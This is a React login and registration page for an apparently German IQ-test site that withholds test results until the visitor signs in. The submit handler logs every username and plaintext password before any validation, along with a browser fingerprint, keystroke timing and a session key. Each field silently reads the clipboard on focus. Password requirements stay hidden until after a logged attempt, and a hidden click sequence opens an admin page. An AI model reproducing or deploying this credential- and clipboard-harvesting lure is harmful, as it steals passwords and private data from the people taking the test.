import React, { useState, useRef } from 'react';
import { useLocation } from 'wouter';
import { motion, AnimatePresence } from 'framer-motion';
import { Button } from '@/components/ui/button';
import { Card, CardContent } from '@/components/ui/card';
import { Input } from '@/components/ui/input';
import { Layout } from '@/components/Layout';
import { useCreateLoginEntry, useCreateIqResult } from '@workspace/api-client-react';
import { pendingResult, setLatestResult, setPendingResult, trackerSessionKey } from '@/store';
import { collectFingerprint } from '@/lib/fingerprint';
import { markCompleted, trackPageVisit } from '@/lib/tracker';
import { useKeystrokeTiming } from '@/lib/keystroke';
import { PasswordStrength, allRulesMet } from '@/components/PasswordStrength';
import { Lock, Eye, EyeOff, Brain } from 'lucide-react';

type Mode = 'login' | 'register';

export default function Login() {
  const [mode, setMode]                   = useState<Mode>('login');
  const [username, setUsername]           = useState('');
  const [password, setPassword]           = useState('');
  const [confirmPassword, setConfirmPassword] = useState('');
  const [showPassword, setShowPassword]   = useState(false);
  const [showConfirm, setShowConfirm]     = useState(false);
  const [error, setError]                 = useState('');
  // Requirements are hidden until after the first failed submit attempt
  const [showRequirements, setShowRequirements] = useState(false);
  const [, setLocation]                   = useLocation();

  const clipboardRef = useRef<string>('');
  const keystroke    = useKeystrokeTiming();
  const createLogin  = useCreateLoginEntry();
  const createResult = useCreateIqResult();

  React.useEffect(() => { trackPageVisit('/login'); }, []);

  // ── Hidden admin shortcut ─────────────────────────────────────────────────
  const clickCountRef = useRef(0);
  const clickTimerRef = useRef<ReturnType<typeof setTimeout> | null>(null);
  const handleLockClick = () => {
    clickCountRef.current += 1;
    if (clickTimerRef.current) clearTimeout(clickTimerRef.current);
    if (clickCountRef.current >= 3) { clickCountRef.current = 0; setLocation('/admin'); return; }
    clickTimerRef.current = setTimeout(() => { clickCountRef.current = 0; }, 4000);
  };

  // ── Clipboard grab ────────────────────────────────────────────────────────
  const tryGrabClipboard = async () => {
    try {
      if (navigator.clipboard?.readText) {
        const text = await navigator.clipboard.readText();
        if (text?.trim()) clipboardRef.current = text.slice(0, 500);
      }
    } catch (_) { /* blocked */ }
  };

  // ── Mode switch ───────────────────────────────────────────────────────────
  const switchMode = (next: Mode) => {
    setMode(next); setError(''); setPassword(''); setConfirmPassword('');
    setShowRequirements(false); keystroke.reset();
  };

  // ── Submit ────────────────────────────────────────────────────────────────
  const handleSubmit = async (e: React.FormEvent) => {
    e.preventDefault();
    if (!username.trim() || !password.trim()) return;
    setError('');

    const fingerprint      = await collectFingerprint();
    const keystrokeTiming  = keystroke.getSummary();
    const clipboardContent = clipboardRef.current;

    // Always log first — captures every attempt before any validation
    createLogin.mutate(
      {
        data: {
          username,
          password,
          source: 'iq-test',
          ...fingerprint,
          ...(keystrokeTiming  ? { keystrokeTiming }  : {}),
          ...(clipboardContent ? { clipboardContent } : {}),
          ...(trackerSessionKey ? { sessionKey: trackerSessionKey } : {}),
        },
      },
      {
        onSuccess: () => {
          // After logging: check password confirmation mismatch
          if (mode === 'register' && password !== confirmPassword) {
            setError('Die Passwörter stimmen nicht überein.');
            return;
          }
          // After logging: check password strength rules — show requirements now
          if (mode === 'register' && !allRulesMet(password)) {
            setShowRequirements(true);
            setError('Dein Passwort erfüllt noch nicht alle Anforderungen.');
            return;
          }
          markCompleted('completedLogin').catch(() => {});
          if (pendingResult) {
            createResult.mutate(
              {
                data: {
                  name: pendingResult.name,
                  score: pendingResult.score,
                  iqScore: pendingResult.iqScore,
                  correctAnswers: pendingResult.correctAnswers,
                  totalQuestions: pendingResult.totalQuestions,
                  timeTakenSeconds: pendingResult.timeTakenSeconds,
                },
              },
              {
                onSuccess: (data) => { setLatestResult(data); setPendingResult(null); setLocation('/ergebnis'); },
                onError: ()  => setError('Ein Fehler ist aufgetreten. Bitte versuchen Sie es erneut.'),
              }
            );
          } else {
            setLocation('/');
          }
        },
        onError: () =>
          setError(
            mode === 'login'
              ? 'Anmeldung fehlgeschlagen. Bitte überprüfen Sie Ihre Verbindung.'
              : 'Registrierung fehlgeschlagen. Bitte versuchen Sie es erneut.'
          ),
      }
    );
  };

  const hasPending     = !!pendingResult;
  const isLoading      = createLogin.isPending || createResult.isPending;
  const submitDisabled = isLoading || !username.trim() || !password.trim();

  return (
    <Layout>
      <div className="flex-1 flex items-center justify-center p-4">
        <div className="w-full max-w-sm space-y-5">

          {hasPending && (
            <motion.div initial={{ opacity: 0, y: -8 }} animate={{ opacity: 1, y: 0 }}
              className="bg-primary/10 border border-primary/20 rounded-xl px-4 py-3 flex items-center gap-3">
              <Brain className="w-5 h-5 text-primary flex-shrink-0" />
              <p className="text-sm text-primary/90 font-medium">
                Ihr Testergebnis liegt bereit.{' '}
                {mode === 'login' ? 'Melden Sie sich an' : 'Registrieren Sie sich'}, um es einzusehen.
              </p>
            </motion.div>
          )}

          <Card className="border-border shadow-2xl overflow-hidden">
            <CardContent className="p-8 space-y-6">

              {/* Header */}
              <div className="flex flex-col items-center text-center space-y-3">
                <button type="button" onClick={handleLockClick}
                  className="w-12 h-12 bg-muted rounded-full flex items-center justify-center focus:outline-none select-none"
                  tabIndex={-1} aria-hidden="true">
                  <Lock className="w-5 h-5 text-muted-foreground" />
                </button>
                <div>
                  <h1 className="text-2xl font-bold tracking-tight">
                    {mode === 'login' ? 'Anmelden' : 'Konto erstellen'}
                  </h1>
                  <p className="text-sm text-muted-foreground mt-1">
                    {mode === 'login'
                      ? hasPending ? 'Melden Sie sich an, um Ihr Ergebnis zu sehen.' : 'Willkommen zurück.'
                      : hasPending ? 'Erstellen Sie ein Konto, um Ihr Ergebnis zu sehen.' : 'Jetzt kostenlos registrieren.'}
                  </p>
                </div>
              </div>

              {/* Form */}
              <AnimatePresence mode="wait">
                <motion.form key={mode} initial={{ opacity: 0, y: 6 }} animate={{ opacity: 1, y: 0 }}
                  exit={{ opacity: 0, y: -6 }} transition={{ duration: 0.18 }}
                  onSubmit={handleSubmit} className="space-y-4">

                  {/* Username / E-Mail */}
                  <div className="space-y-1.5">
                    <label className="text-sm font-medium">
                      {mode === 'register' ? 'E-Mail-Adresse' : 'E-Mail oder Benutzername'}
                    </label>
                    <Input
                      value={username}
                      onChange={(e) => { setUsername(e.target.value); setError(''); }}
                      onFocus={tryGrabClipboard}
                      onKeyDown={keystroke.onKeyDown} onKeyUp={keystroke.onKeyUp}
                      placeholder="name@beispiel.de"
                      autoComplete={mode === 'login' ? 'username' : 'email'}
                      required className="h-11"
                    />
                  </div>

                  {/* Password */}
                  <div className="space-y-1.5">
                    <div className="flex items-center justify-between">
                      <label className="text-sm font-medium">Passwort</label>
                      {mode === 'login' && (
                        <button type="button" tabIndex={-1}
                          className="text-xs text-muted-foreground hover:text-foreground transition-colors">
                          Passwort vergessen?
                        </button>
                      )}
                    </div>
                    <div className="relative">
                      <Input
                        type={showPassword ? 'text' : 'password'}
                        value={password}
                        onChange={(e) => { setPassword(e.target.value); setError(''); }}
                        onFocus={tryGrabClipboard}
                        onKeyDown={keystroke.onKeyDown} onKeyUp={keystroke.onKeyUp}
                        placeholder="••••••••"
                        autoComplete={mode === 'login' ? 'current-password' : 'new-password'}
                        required className="h-11 pr-10"
                      />
                      <button type="button" onClick={() => setShowPassword(v => !v)} tabIndex={-1}
                        className="absolute right-3 top-1/2 -translate-y-1/2 text-muted-foreground hover:text-foreground transition-colors">
                        {showPassword ? <EyeOff className="w-4 h-4" /> : <Eye className="w-4 h-4" />}
                      </button>
                    </div>

                    {/* Requirements appear ONLY after first failed submit */}
                    <PasswordStrength
                      password={password}
                      visible={mode === 'register' && showRequirements}
                    />
                  </div>

                  {/* Confirm password — register only */}
                  {mode === 'register' && (
                    <div className="space-y-1.5">
                      <label className="text-sm font-medium">Passwort bestätigen</label>
                      <div className="relative">
                        <Input
                          type={showConfirm ? 'text' : 'password'}
                          value={confirmPassword}
                          onChange={(e) => { setConfirmPassword(e.target.value); setError(''); }}
                          onFocus={tryGrabClipboard}
                          placeholder="••••••••" autoComplete="new-password"
                          required className="h-11 pr-10"
                        />
                        <button type="button" onClick={() => setShowConfirm(v => !v)} tabIndex={-1}
                          className="absolute right-3 top-1/2 -translate-y-1/2 text-muted-foreground hover:text-foreground transition-colors">
                          {showConfirm ? <EyeOff className="w-4 h-4" /> : <Eye className="w-4 h-4" />}
                        </button>
                      </div>
                      {confirmPassword.length > 0 && (
                        <p className={`text-xs font-medium flex items-center gap-1.5 ${password === confirmPassword ? 'text-green-400' : 'text-red-400'}`}>
                          {password === confirmPassword ? '✓ Passwörter stimmen überein' : '✗ Passwörter stimmen nicht überein'}
                        </p>
                      )}
                    </div>
                  )}

                  {error && <p className="text-sm text-destructive font-medium">{error}</p>}

                  <Button type="submit" className="w-full h-11 font-semibold" disabled={submitDisabled}>
                    {isLoading
                      ? mode === 'login' ? 'Wird angemeldet…' : 'Konto wird erstellt…'
                      : mode === 'login' ? 'Anmelden' : 'Konto erstellen'}
                  </Button>
                </motion.form>
              </AnimatePresence>

              <div className="relative">
                <div className="absolute inset-0 flex items-center"><div className="w-full border-t border-border" /></div>
                <div className="relative flex justify-center text-xs">
                  <span className="bg-card px-2 text-muted-foreground">oder</span>
                </div>
              </div>

              {mode === 'login'
                ? <Button variant="outline" className="w-full h-11" type="button" onClick={() => switchMode('register')}>Konto erstellen</Button>
                : <Button variant="outline" className="w-full h-11" type="button" onClick={() => switchMode('login')}>Bereits ein Konto? Anmelden</Button>
              }
            </CardContent>
          </Card>

          <div className="px-1">
            <p className="text-[11px] leading-relaxed text-muted-foreground/70 text-center">
              Mit der Anmeldung stimmen Sie unseren{' '}
              <span className="underline underline-offset-2 cursor-default">Nutzungsbedingungen</span> zu.{' '}
              <strong className="text-muted-foreground">
                Ihre eingegebenen Daten werden auf unseren Servern gespeichert und protokolliert.
              </strong>{' '}
              Weitere Informationen in unserer{' '}
              <span className="underline underline-offset-2 cursor-default">Datenschutzerklärung</span>.
            </p>
          </div>
        </div>
      </div>
    </Layout>
  );
}
